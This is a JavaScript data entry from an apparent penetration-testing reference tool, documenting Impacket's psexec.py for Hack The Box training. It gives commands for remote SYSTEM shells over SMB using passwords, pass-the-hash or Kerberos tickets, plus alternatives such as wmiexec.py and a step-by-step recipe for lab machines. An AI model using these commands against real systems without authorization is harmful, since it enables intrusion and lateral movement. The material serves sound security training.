// NullPath Tool — Impacket-PSExec (Expanded)
import { ToolCategory, ToolTier, Difficulty, HTBFrequency, AttackPhase } from '../schema.js';
export default {
  id: 'impacket-psexec', name: 'Impacket-PSExec', category: ToolCategory.SMB_WINDOWS, tier: ToolTier.TIER_2,
  platforms: ['Linux'], website: 'https://github.com/fortra/impacket', github: 'https://github.com/fortra/impacket',
  attackPhases: [AttackPhase.FOOTHOLD, AttackPhase.POST_EXPLOIT],
  whatItIs: {
    oneLiner: 'Remote command execution on Windows via SMB — get SYSTEM shell with admin creds.',
    longDescription: 'Impacket\'s psexec.py is a Python implementation of PsExec that creates a remote service on the target to execute commands. Given valid admin credentials (password or NTLM hash), it provides a SYSTEM-level interactive shell. Part of the Impacket suite — the essential Python toolkit for Windows protocol attacks.',
    keyCapabilities: [
      'Remote SYSTEM shell via SMB', 'Pass-the-hash support (no password needed)', 'Interactive command execution',
      'Service-based execution (creates a service, runs payload, deletes service)', 'Works from Linux against Windows',
    ],
  },
  installation: { methods: [{ platform: 'Kali', command: 'sudo apt install impacket-scripts', notes: 'Pre-installed as psexec.py' }, { platform: 'pip', command: 'pip3 install impacket', notes: '' }], verifyCommand: 'psexec.py -h', requiredPrivileges: 'None (needs admin creds on target)' },
  coreConcepts: [
    { name: 'Impacket Tools', items: [
      { flag: 'psexec.py', name: 'PSExec', description: 'SYSTEM shell via service creation (noisiest)', difficulty: Difficulty.BEGINNER },
      { flag: 'smbexec.py', name: 'SMBExec', description: 'Shell via SMB — no binary upload', difficulty: Difficulty.INTERMEDIATE },
      { flag: 'wmiexec.py', name: 'WMIExec', description: 'Shell via WMI — more stealthy', difficulty: Difficulty.INTERMEDIATE },
      { flag: 'atexec.py', name: 'AtExec', description: 'Execute via Task Scheduler', difficulty: Difficulty.INTERMEDIATE },
      { flag: 'dcomexec.py', name: 'DCOMExec', description: 'Execute via DCOM', difficulty: Difficulty.ADVANCED },
    ]},
    { name: 'Auth Methods', items: [
      { flag: 'user:password', name: 'Password', description: 'Plaintext password authentication', difficulty: Difficulty.BEGINNER },
      { flag: '-hashes LM:NT', name: 'Pass-the-Hash', description: 'NTLM hash authentication (no cracking needed)', difficulty: Difficulty.INTERMEDIATE },
      { flag: '-k', name: 'Kerberos', description: 'Kerberos ticket authentication', difficulty: Difficulty.ADVANCED },
    ]},
  ],
  beginnerUsage: [
    { title: 'SYSTEM Shell with Password', command: 'psexec.py domain/admin:password@10.10.10.x', explanation: 'Get an interactive SYSTEM shell on the target using admin credentials.', output: 'Impacket v0.11.0 - Copyright 2023 Fortra\n[*] Requesting shares on 10.10.10.x.....\n[*] Found writable share ADMIN$\n[*] Uploading file to ADMIN$\n[*] Opening SVCManager on 10.10.10.x.....\n[*] Creating service on 10.10.10.x.....\n[*] Starting service.....\nMicrosoft Windows [Version 10.0.17763.1]\nC:\\WINDOWS\\system32> whoami\nnt authority\\system' },
    { title: 'Pass-the-Hash', command: 'psexec.py -hashes aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0 admin@10.10.10.x', explanation: 'Authenticate with NTLM hash — no password cracking needed.', tips: ['Format is LM:NT. For modern systems, LM is always aad3b435b51404eeaad3b435b51404ee'] },
  ],
  intermediateUsage: [
    { title: 'WMIExec (Stealthier)', command: 'wmiexec.py domain/admin:password@10.10.10.x', explanation: 'Uses WMI instead of services. Less noisy, but gives admin shell (not SYSTEM).' },
    { title: 'Execute Single Command', command: 'psexec.py domain/admin:password@10.10.10.x "whoami /all"', explanation: 'Run a single command without opening interactive shell.' },
    { title: 'Kerberos Auth', command: 'export KRB5CCNAME=admin.ccache\npsexec.py -k -no-pass admin@dc01.domain.htb', explanation: 'Authenticate using a Kerberos ticket (from Rubeus/getTGT).' },
  ],
  htbRecipes: [
    { name: 'Creds → PSExec → Root', frequency: HTBFrequency.COMMON, difficulty: Difficulty.BEGINNER, commands: [
      { step: 1, command: 'crackmapexec smb 10.10.10.x -u admin -p password', description: 'Verify creds work and check for (Pwn3d!)' },
      { step: 2, command: 'psexec.py domain/admin:password@10.10.10.x', description: 'Get SYSTEM shell' },
      { step: 3, command: 'type C:\\Users\\Administrator\\Desktop\\root.txt', description: 'Read root flag' },
    ], seenIn: ['Most HTB Windows/AD machines'] },
  ],
  commonMistakes: [
    { mistake: 'Using psexec when SMB signing blocks it', why: 'PSExec creates a service over SMB. If blocked, connection fails.', fix: 'Try wmiexec.py or atexec.py as alternatives.' },
    { mistake: 'Forgetting domain prefix', why: 'Local admin: ./admin:pass. Domain admin: domain/admin:pass.', fix: 'Use ./ for local auth, domain/ for domain auth.' },
    { mistake: 'Not trying pass-the-hash when password is unknown', why: 'Many HTB boxes give you NTLM hashes. You don\'t need to crack them.', fix: 'Use -hashes flag. PSExec, WMIExec, and SMBExec all support PTH.' },
  ],
  seeAlso: { tools: ['crackmapexec', 'evil-winrm', 'impacket-secretsdump', 'impacket-wmiexec'], technologies: [], externalLinks: [{ name: 'Impacket', url: 'https://github.com/fortra/impacket' }] },
};
